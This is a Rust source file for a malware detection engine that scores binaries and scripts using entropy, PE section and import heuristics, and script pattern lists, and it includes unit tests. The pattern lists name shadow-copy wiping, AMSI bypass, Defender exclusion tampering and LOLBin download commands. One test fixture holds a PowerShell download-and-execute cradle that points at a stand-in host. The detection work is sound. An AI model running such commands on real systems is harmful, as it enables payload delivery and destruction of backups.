//! AI/ML Zero-Day Heuristic Engine & Goblin Binary Analyzer.
//! Extracts a 28-feature vector from PE/ELF binaries and scripts, runs a
//! calibrated two-layer neural/logistic risk scorer, and yields explainable verdicts.

use engine_asm::{analyze_entropy, scan_single_byte_xor};
use goblin::Object;
use serde::{Deserialize, Serialize};
use std::path::Path;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ThreatVerdict {
    Clean,
    Suspicious,
    Malicious,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AiAnalysisReport {
    pub ai_score: f32,
    pub verdict: ThreatVerdict,
    pub file_type: String,
    pub entropy: f64,
    pub chi_square: f64,
    pub has_pe_signature: bool,
    pub xor_obfuscation: Option<String>,
    pub reasons: Vec<String>,
    pub feature_summary: Vec<(String, f32)>,
}

const SUSPICIOUS_INJECTION_APIS: &[&str] = &[
    "virtualallocex",
    "writeprocessmemory",
    "createremotethread",
    "ntunmapviewofsection",
    "setthreadcontext",
    "queueuserapc",
    "ntwritevirtualmemory",
    "rtlcreateuserthread",
];

const SUSPICIOUS_STEALER_APIS: &[&str] = &[
    "cryptunprotectdata",
    "setwindowshookex",
    "getasynckeystate",
    "minidumpwritedump",
    "lsalookup",
    "urldownloadtofile",
];

const SUSPICIOUS_CRYPTO_APIS: &[&str] = &[
    "cryptencrypt",
    "cryptgenkey",
    "bcryptencrypt",
    "vssadmin",
    "shellexecute",
];

fn contains_bytes(haystack: &[u8], needle: &[u8]) -> bool {
    if needle.is_empty() || haystack.len() < needle.len() {
        return false;
    }
    haystack.windows(needle.len()).any(|w| w == needle)
}

fn is_known_installer_or_archive_overlay(
    pe: &goblin::pe::PE,
    data: &[u8],
    max_raw_end: usize,
) -> bool {
    for sec in &pe.sections {
        let sname = String::from_utf8_lossy(&sec.name)
            .trim_end_matches('\0')
            .to_ascii_lowercase();
        if sname.contains(".wixburn") || sname.contains(".nsis") || sname.contains("inno") {
            return true;
        }
    }

    let head = &data[..data.len().min(262_144)];
    const MARKERS: &[&[u8]] = &[
        b"NullsoftInst",
        b"Nullsoft.NSIS",
        b"Inno Setup",
        b"InstallShield",
        b"ISSetup",
        b"7z\xBC\xAF\x27\x1C",
        b"Rar!\x1A\x07",
        b"MSCF",
    ];
    if MARKERS.iter().any(|m| contains_bytes(head, m)) {
        return true;
    }

    if max_raw_end < data.len() {
        let ov_end = (max_raw_end + 65_536).min(data.len());
        let ov_head = &data[max_raw_end..ov_end];
        if ov_head.starts_with(b"PK\x03\x04")
            || ov_head.starts_with(b"\x1F\x8B")
            || ov_head.starts_with(b"BZh")
            || ov_head.starts_with(b"ISc(")
            || MARKERS.iter().any(|m| contains_bytes(ov_head, m))
        {
            return true;
        }
    }

    let tail_start = data.len().saturating_sub(16_384);
    let tail = &data[tail_start..];
    tail.ends_with(b"UVNSFX01") || contains_bytes(tail, b"MEI\x0c\x0b\x0a\x0b\x0e")
}
const PACKER_SECTION_NAMES: &[&str] = &[
    "upx", ".upx", "aspack", "themida", "vmprotect", ".vmp", "mpress", ".enigma", "petite",
];

/// Analyze a file's raw bytes and path with ASM entropy, SIMD XOR scan, Goblin PE/ELF,
/// script analysis, and the 28-feature neural heuristic model.
pub fn analyze_with_ai(path: &Path, data: &[u8]) -> AiAnalysisReport {
    let mut features = [0.0f32; 28];
    let mut reasons: Vec<String> = Vec::new();

    let ent = analyze_entropy(data);
    let entropy_norm = (ent.shannon_entropy / 8.0) as f32;
    features[0] = entropy_norm;
    features[1] = if ent.shannon_entropy > 7.2 { 1.0 } else { 0.0 };
    features[2] = if ent.shannon_entropy > 6.6 && ent.chi_square < 450.0 {
        1.0
    } else {
        0.0
    };

    if ent.shannon_entropy > 7.35 && data.len() > 2048 {
        reasons.push(format!(
            "High Shannon entropy ({:.2}/8.0) indicates packing or encryption",
            ent.shannon_entropy
        ));
    }

    // SIMD differential XOR scan for hidden PE/script markers
    // Skip key 0x20 when the slice is merely plain uppercase/lowercase ASCII (e.g. "POWERSHELL")
    let mut xor_hit: Option<String> = None;
    for (label, needle) in [
        ("Hidden DOS/PE stub", b"This program cannot be run" as &[u8]),
        ("Hidden PowerShell", b"powershell"),
        ("Hidden HTTP dropper", b"http://"),
    ] {
        if let Some((key, off)) = scan_single_byte_xor(data, needle) {
            if key == 0x20
                && off + needle.len() <= data.len()
                && data[off..off + needle.len()].eq_ignore_ascii_case(needle)
            {
                continue;
            }
            xor_hit = Some(format!("{label} (XOR 0x{key:02X} @ 0x{off:X})"));
            features[3] = 1.0;
            reasons.push(format!(
                "AVX2/SIMD detected XOR-obfuscated payload: {label} (key 0x{key:02X})"
            ));
            break;
        }
    }

    let name_lower = path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    let ext_lower = path
        .extension()
        .and_then(|s| s.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();

    // Double extension masquerading (e.g. document.pdf.exe)
    let double_ext = [".pdf.exe", ".doc.exe", ".docx.exe", ".jpg.exe", ".png.exe", ".txt.scr", ".pdf.scr"]
        .iter()
        .any(|pat| name_lower.ends_with(pat));
    if double_ext {
        features[4] = 1.0;
        reasons.push("Double-extension masquerading filename detected".into());
    }

    let path_str = path.to_string_lossy().to_ascii_lowercase();
    let in_temp_or_appdata = path_str.contains("\\temp\\")
        || path_str.contains("\\appdata\\local\\temp")
        || path_str.contains("\\users\\public\\");
    if in_temp_or_appdata {
        features[5] = 1.0;
    }

    let mut file_type = if ext_lower.is_empty() {
        "Binary/Data".to_string()
    } else {
        ext_lower.to_uppercase()
    };

    let mut has_signature = false;
    let mut is_resource_only_dll = false;
    let mut installer_overlay = false;
    let mut rwx_sections = 0usize;
    let mut packer_sections = 0usize;
    let mut inj_hits = 0usize;
    let mut system_masquerade = false;

    // Binary structural analysis via Goblin
    if data.len() >= 64 {
        match Object::parse(data) {
            Ok(Object::PE(pe)) => {
                file_type = if pe.is_64 { "PE64" } else { "PE32" }.to_string();
                features[6] = 1.0;

                // Section heuristics
                let mut high_ent_sections = 0usize;
                let mut max_raw_end = 0usize;

                for sec in &pe.sections {
                    let sname = String::from_utf8_lossy(&sec.name)
                        .trim_end_matches('\0')
                        .to_ascii_lowercase();
                    if PACKER_SECTION_NAMES.iter().any(|p| sname.contains(p)) {
                        packer_sections += 1;
                    }
                    // IMAGE_SCN_MEM_EXECUTE (0x20000000) | WRITE (0x80000000)
                    let chars = sec.characteristics;
                    if (chars & 0x2000_0000) != 0 && (chars & 0x8000_0000) != 0 {
                        rwx_sections += 1;
                    }
                    let start = sec.pointer_to_raw_data as usize;
                    let size = sec.size_of_raw_data as usize;
                    let end = start.saturating_add(size).min(data.len());
                    max_raw_end = max_raw_end.max(end);
                    if end > start + 256 {
                        let s_ent = engine_asm::fast_shannon_entropy(&data[start..end]);
                        if s_ent > 7.25 {
                            high_ent_sections += 1;
                        }
                    }
                }

                let has_exec_section = pe
                    .sections
                    .iter()
                    .any(|s| (s.characteristics & 0x2000_0000) != 0);
                is_resource_only_dll =
                    pe.is_lib && (!has_exec_section || (pe.entry == 0 && pe.imports.is_empty()));

                if rwx_sections > 0 {
                    features[7] = (rwx_sections as f32 / 3.0).min(1.0);
                    reasons.push(format!(
                        "{rwx_sections} PE section(s) marked Read-Write-Execute (RWX)"
                    ));
                }
                if packer_sections > 0 {
                    features[8] = 1.0;
                    reasons.push("Known executable packer section name detected".into());
                }
                if high_ent_sections > 0 && !is_resource_only_dll {
                    features[9] = (high_ent_sections as f32 / 3.0).min(1.0);
                }

                // Overlay size check
                if data.len() > max_raw_end + 65536 {
                    let overlay_ratio = (data.len() - max_raw_end) as f32 / data.len() as f32;
                    features[10] = overlay_ratio.min(1.0);
                    if overlay_ratio > 0.55 {
                        reasons.push(format!(
                            "Large appended PE overlay ({:.0}% of file)",
                            overlay_ratio * 100.0
                        ));
                    }
                }

                // Embedded Certificate Table check (followed by offline WinVerifyTrust in scanner.rs)
                has_signature = pe
                    .header
                    .optional_header
                    .and_then(|opt| opt.data_directories.get_certificate_table().copied())
                    .map(|dir| dir.size > 0 && dir.virtual_address > 0)
                    .unwrap_or(false);
                if !has_signature {
                    features[11] = 1.0;
                }

                // Suspicious import analysis
                let mut steal_hits = 0usize;
                let mut crypto_hits = 0usize;
                for imp in &pe.imports {
                    let fn_name = imp.name.to_ascii_lowercase();
                    if SUSPICIOUS_INJECTION_APIS.iter().any(|a| fn_name.contains(a)) {
                        inj_hits += 1;
                    }
                    if SUSPICIOUS_STEALER_APIS.iter().any(|a| fn_name.contains(a)) {
                        steal_hits += 1;
                    }
                    if SUSPICIOUS_CRYPTO_APIS.iter().any(|a| fn_name.contains(a)) {
                        crypto_hits += 1;
                    }
                }
                features[12] = (inj_hits as f32 / 3.0).min(1.0);
                features[13] = (steal_hits as f32 / 3.0).min(1.0);
                features[14] = (crypto_hits as f32 / 3.0).min(1.0);

                if inj_hits >= 2 {
                    reasons.push(format!(
                        "Imports {inj_hits} process-injection Win32 APIs"
                    ));
                }
                if steal_hits >= 2 {
                    reasons.push(format!(
                        "Imports {steal_hits} credential-theft / hook / network-dropper APIs"
                    ));
                }
                if !is_resource_only_dll && pe.imports.len() <= 3 && ent.shannon_entropy > 6.8 {
                    features[15] = 1.0;
                    reasons.push("Minimal IAT combined with high entropy (likely packed/stub)".into());
                }
                if pe.sections.len() <= 2 && !is_resource_only_dll {
                    features[16] = 1.0;
                }

                installer_overlay = is_known_installer_or_archive_overlay(&pe, data, max_raw_end);
                if installer_overlay
                    && rwx_sections == 0
                    && packer_sections == 0
                    && inj_hits < 2
                    && features[3] == 0.0
                    && features[4] == 0.0
                {
                    features[1] = 0.0;
                    features[2] = 0.0;
                    features[9] = 0.0;
                    features[10] = 0.0;
                    reasons.retain(|r| {
                        !r.contains("High Shannon entropy") && !r.contains("Large appended PE overlay")
                    });
                }

                // System binary name masquerading outside Windows system folders
                const CRITICAL_WIN_BINARIES: &[&str] = &[
                    "svchost.exe",
                    "lsass.exe",
                    "csrss.exe",
                    "services.exe",
                    "smss.exe",
                    "winlogon.exe",
                    "runtimebroker.exe",
                ];
                let in_win_sys_dir = path_str.contains("\\windows\\system32\\")
                    || path_str.contains("\\windows\\syswow64\\")
                    || path_str.contains("\\windows\\winsxs\\")
                    || path_str.contains("\\windows\\boot\\");
                if !has_signature
                    && CRITICAL_WIN_BINARIES.iter().any(|b| name_lower == *b)
                    && !in_win_sys_dir
                {
                    system_masquerade = true;
                    reasons.push(
                        "Unsigned executable masquerading as a Windows system process outside System32"
                            .into(),
                    );
                }
            }
            Ok(Object::Elf(elf)) => {
                file_type = if elf.is_64 { "ELF64" } else { "ELF32" }.to_string();
                features[17] = 1.0;
                if elf.section_headers.is_empty() {
                    features[18] = 1.0;
                    reasons.push("Stripped ELF with missing section headers".into());
                }
            }
            _ => {}
        }
    }

    // Script & text payload analysis (.ps1, .bat, .vbs, .js, .hta, .cmd, .py)
    let is_script = matches!(
        ext_lower.as_str(),
        "ps1" | "bat" | "cmd" | "vbs" | "vbe" | "js" | "jse" | "hta" | "wsf" | "py"
    );
    let mut script_hits = 0usize;
    if is_script || features[6] == 0.0 {
        let sample_len = data.len().min(262_144);
        let text = String::from_utf8_lossy(&data[..sample_len]).to_ascii_lowercase();

        for (idx, (pattern, desc)) in [
            ("-encodedcommand", "Encoded PowerShell command"),
            ("frombase64string", "Base64 payload decoding"),
            ("invoke-expression", "Dynamic Invoke-Expression execution"),
            ("amsiutils", "AMSI bypass attempt"),
            ("vssadmin delete shadows", "Shadow copy wipe command"),
            ("wscript.shell", "WScript.Shell command execution"),
            ("downloadstring(", "Remote script download cradle"),
            ("urldownloadtofile", "File download API in script"),
            ("add-mppreference -exclusionpath", "Defender exclusion tampering"),
            ("net user ", "Account manipulation command"),
        ]
        .iter()
        .enumerate()
        {
            if text.contains(pattern) {
                script_hits += 1;
                if 19 + idx < 28 {
                    features[19 + idx] = 1.0;
                }
                reasons.push((*desc).to_string());
            }
        }

        for (lolbin_pat, desc) in [
            ("certutil -urlcache", "Certutil LOLBin remote download"),
            ("bitsadmin /transfer", "Bitsadmin remote file transfer"),
            ("attrib +h +s", "Hidden+System attribute hiding (USB worm technique)"),
            ("rundll32 javascript:", "Rundll32 script execution"),
            ("regsvr32 /i:http", "Regsvr32 remote scriptlet execution"),
        ] {
            if text.contains(lolbin_pat) {
                script_hits += 2;
                features[25] = 1.0;
                reasons.push(desc.to_string());
            }
        }

        if is_script && script_hits >= 2 {
            file_type = format!("Script ({})", ext_lower.to_uppercase());
        }
    }

    // Calibrated two-layer scoring model (non-linear hidden interactions + bounded logistic output)
    let hidden_packed_injector =
        (features[1] * 0.45 + features[7] * 0.55 + features[12] * 0.8 + features[11] * 0.25)
            .clamp(0.0, 1.5);
    let hidden_script_dropper =
        (features[19] + features[20] + features[21] + features[22] + features[23] + features[25])
            * 0.35;
    let hidden_evasion =
        (features[3] * 1.15 + features[4] * 1.1 + features[5] * 0.35 + features[8] * 0.75)
            .clamp(0.0, 2.0);
    let hidden_stealer =
        (features[13] * 0.9 + features[14] * 0.6 + features[15] * 0.7 + features[10] * 0.45)
            .clamp(0.0, 1.8);

    let sig_bias = if has_signature && features[3] == 0.0 && rwx_sections == 0 && packer_sections == 0
    {
        -0.65
    } else {
        0.0
    };
    let masq_boost = if system_masquerade { 2.4 } else { 0.0 };

    let raw_logit = -2.85
        + sig_bias
        + masq_boost
        + features[0] * 0.85
        + features[2] * 0.65
        + features[9] * 0.75
        + features[16] * 0.30
        + features[18] * 0.80
        + features[24] * 0.85
        + features[26] * 0.75
        + features[27] * 1.05
        + hidden_packed_injector * 1.65
        + hidden_script_dropper * 2.55
        + hidden_evasion * 1.85
        + hidden_stealer * 1.45;

    let prob = 1.0 / (1.0 + (-raw_logit).exp());
    let mut ai_score = (prob * 100.0).clamp(0.0, 99.9);

    // Calibration guard: normal unsigned scripts/files with zero suspicious indicators stay low-risk
    if reasons.is_empty() && features[3] == 0.0 && features[4] == 0.0 && features[12] == 0.0 {
        ai_score = ai_score.min(18.0);
    }

    // Compressed binary/cache blobs (non-PE, non-ELF, non-script) without XOR or masquerade
    if features[6] == 0.0
        && features[17] == 0.0
        && !is_script
        && features[3] == 0.0
        && features[4] == 0.0
    {
        ai_score = ai_score.min(22.0);
        reasons.retain(|r| !r.contains("High Shannon entropy"));
    }

    // Resource-only DLLs (bootres.dll, .mui, icon/font packs) have zero executable code
    if is_resource_only_dll && features[3] == 0.0 && features[4] == 0.0 {
        ai_score = ai_score.min(10.0);
        reasons.clear();
    }

    // Corroborating hard-signal guard: entropy, installer overlays, or generic UI/runtime DLLs alone are NOT threats
    let has_hard_signal = features[3] > 0.0
        || features[4] > 0.0
        || rwx_sections > 0
        || packer_sections > 0
        || inj_hits >= 2
        || script_hits >= 2
        || system_masquerade
        || features[18] > 0.0;
    if features[6] > 0.0 && !has_hard_signal {
        ai_score = ai_score.min(30.0);
        if installer_overlay {
            reasons.clear();
        } else {
            reasons.retain(|r| {
                !r.contains("High Shannon entropy")
                    && !r.contains("Large appended PE overlay")
                    && !r.contains("Minimal IAT")
            });
        }
    }

    let verdict = if ai_score >= 78.0 {
        ThreatVerdict::Malicious
    } else if ai_score >= 52.0 {
        ThreatVerdict::Suspicious
    } else {
        ThreatVerdict::Clean
    };

    let feature_summary = vec![
        ("Entropy".into(), ent.shannon_entropy as f32),
        ("XOR Obfuscation".into(), features[3]),
        ("RWX Sections".into(), features[7]),
        ("Injection APIs".into(), features[12]),
        ("Stealer APIs".into(), features[13]),
        ("Script Risk".into(), hidden_script_dropper.min(1.0)),
    ];

    AiAnalysisReport {
        ai_score,
        verdict,
        file_type,
        entropy: ent.shannon_entropy,
        chi_square: ent.chi_square,
        has_pe_signature: has_signature,
        xor_obfuscation: xor_hit,
        reasons,
        feature_summary,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_ai_catches_obfuscated_powershell_and_xor() {
        let script = b"powershell -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA FromBase64String DownloadString('http://evil.invalid/a.ps1') Invoke-Expression";
        let rep = analyze_with_ai(Path::new("C:\\Users\\test\\AppData\\Local\\Temp\\drop.ps1"), script);
        assert!(rep.ai_score >= 70.0, "expected high score, got {}", rep.ai_score);
        assert_ne!(rep.verdict, ThreatVerdict::Clean);
    }

    #[test]
    fn test_ai_benign_text_is_clean() {
        let readme = b"Unfit Venuzdonoa documentation file. Normal clean UTF-8 text for unit tests.";
        let rep = analyze_with_ai(Path::new("README.txt"), readme);
        assert_eq!(rep.verdict, ThreatVerdict::Clean);
        assert!(rep.ai_score < 25.0);
    }

    #[test]
    fn test_ai_compressed_temp_blob_is_clean() {
        let blob: Vec<u8> = (0..8192).map(|i| ((i * 131 + 17) & 0xFF) as u8).collect();
        let rep = analyze_with_ai(
            Path::new("C:\\Users\\test\\AppData\\Local\\Temp\\msedgeedge_BITS_16052\\payload.bin"),
            &blob,
        );
        assert_eq!(rep.verdict, ThreatVerdict::Clean);
        assert!(rep.ai_score <= 22.0);
    }

    fn build_synthetic_pe(dll: bool, exec_section: bool, sec_name: &[u8; 8], sec_payload: &[u8], overlay: &[u8]) -> Vec<u8> {
        let mut buf = vec![0u8; 0x200];
        // DOS Header
        buf[0] = b'M';
        buf[1] = b'Z';
        buf[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        // PE\0\0 at 0x80
        buf[0x80..0x84].copy_from_slice(b"PE\0\0");
        // COFF Header (20 bytes at 0x84): Machine = i386 (0x014C), NumberOfSections = 1, SizeOfOptionalHeader = 0xE0, Characteristics
        buf[0x84..0x86].copy_from_slice(&0x014Cu16.to_le_bytes());
        buf[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        buf[0x94..0x96].copy_from_slice(&0x00E0u16.to_le_bytes());
        let chars: u16 = if dll { 0x2102 } else { 0x0102 };
        buf[0x96..0x98].copy_from_slice(&chars.to_le_bytes());
        // Optional Header PE32 (0x98, magic 0x010B), 16 data dirs -> section header at 0x98 + 0xE0 = 0x178
        buf[0x98..0x9A].copy_from_slice(&0x010Bu16.to_le_bytes());
        let entry: u32 = if exec_section { 0x1000 } else { 0 };
        buf[0xA8..0xAC].copy_from_slice(&entry.to_le_bytes());
        buf[0xB4..0xB8].copy_from_slice(&0x0040_0000u32.to_le_bytes());
        buf[0xB8..0xBC].copy_from_slice(&0x1000u32.to_le_bytes());
        buf[0xBC..0xC0].copy_from_slice(&0x200u32.to_le_bytes());
        buf[0xD0..0xD4].copy_from_slice(&0x3000u32.to_le_bytes());
        buf[0xD4..0xD8].copy_from_slice(&0x200u32.to_le_bytes());
        buf[0xF4..0xF8].copy_from_slice(&16u32.to_le_bytes());

        // 1st Section Header at 0x178 (40 bytes)
        buf[0x178..0x180].copy_from_slice(sec_name);
        let raw_size = sec_payload.len() as u32;
        buf[0x180..0x184].copy_from_slice(&raw_size.to_le_bytes()); // VirtualSize
        buf[0x184..0x188].copy_from_slice(&0x1000u32.to_le_bytes()); // VirtualAddress
        buf[0x188..0x18C].copy_from_slice(&raw_size.to_le_bytes()); // SizeOfRawData
        buf[0x18C..0x190].copy_from_slice(&0x200u32.to_le_bytes()); // PointerToRawData
        let sec_chars: u32 = if exec_section { 0x6000_0020 } else { 0x4000_0040 };
        buf[0x19C..0x1A0].copy_from_slice(&sec_chars.to_le_bytes());

        buf.extend_from_slice(sec_payload);
        buf.extend_from_slice(overlay);
        buf
    }

    #[test]
    fn test_xor_key_0x20_uppercase_powershell_not_false_positive() {
        let cmd = b"@echo off\r\necho Running POWERSHELL -NoProfile check...\r\n";
        let rep = analyze_with_ai(Path::new("F:\\Windows\\MAS_AIO.cmd"), cmd);
        assert!(rep.xor_obfuscation.is_none(), "case flip should not trigger XOR alert");
    }

    #[test]
    fn test_real_xor_key_0x5a_powershell_still_detected() {
        let mut payload: Vec<u8> = b"aaaa powershell hidden stage bbbb".iter().map(|b| b ^ 0x5A).collect();
        payload.extend(std::iter::repeat(0x5Au8).take(64));
        let rep = analyze_with_ai(Path::new("C:\\Users\\test\\dropper.bin"), &payload);
        assert!(rep.xor_obfuscation.is_some());
    }

    #[test]
    fn test_resource_only_dll_is_clean() {
        let payload: Vec<u8> = (0..16_384).map(|i| ((i * 197 + 43) & 0xFF) as u8).collect();
        let pe = build_synthetic_pe(true, false, b".rsrc\0\0\0", &payload, &[]);
        let rep = analyze_with_ai(Path::new("F:\\Windows\\bootres.dll"), &pe);
        assert_eq!(rep.file_type, "PE32");
        assert_eq!(rep.verdict, ThreatVerdict::Clean);
    }

    #[test]
    fn test_installer_overlay_pe_is_clean() {
        let code = vec![0x90u8; 4096];
        let mut overlay = Vec::from(&b"NullsoftInst____installer_payload"[..]);
        overlay.extend((0..160_000).map(|i| ((i * 179 + 11) & 0xFF) as u8));
        let pe = build_synthetic_pe(false, true, b".text\0\0\0", &code, &overlay);
        let rep = analyze_with_ai(Path::new("F:\\Utils\\WinampSetup.exe"), &pe);
        assert_eq!(rep.file_type, "PE32");
        assert_eq!(rep.verdict, ThreatVerdict::Clean);
    }
}
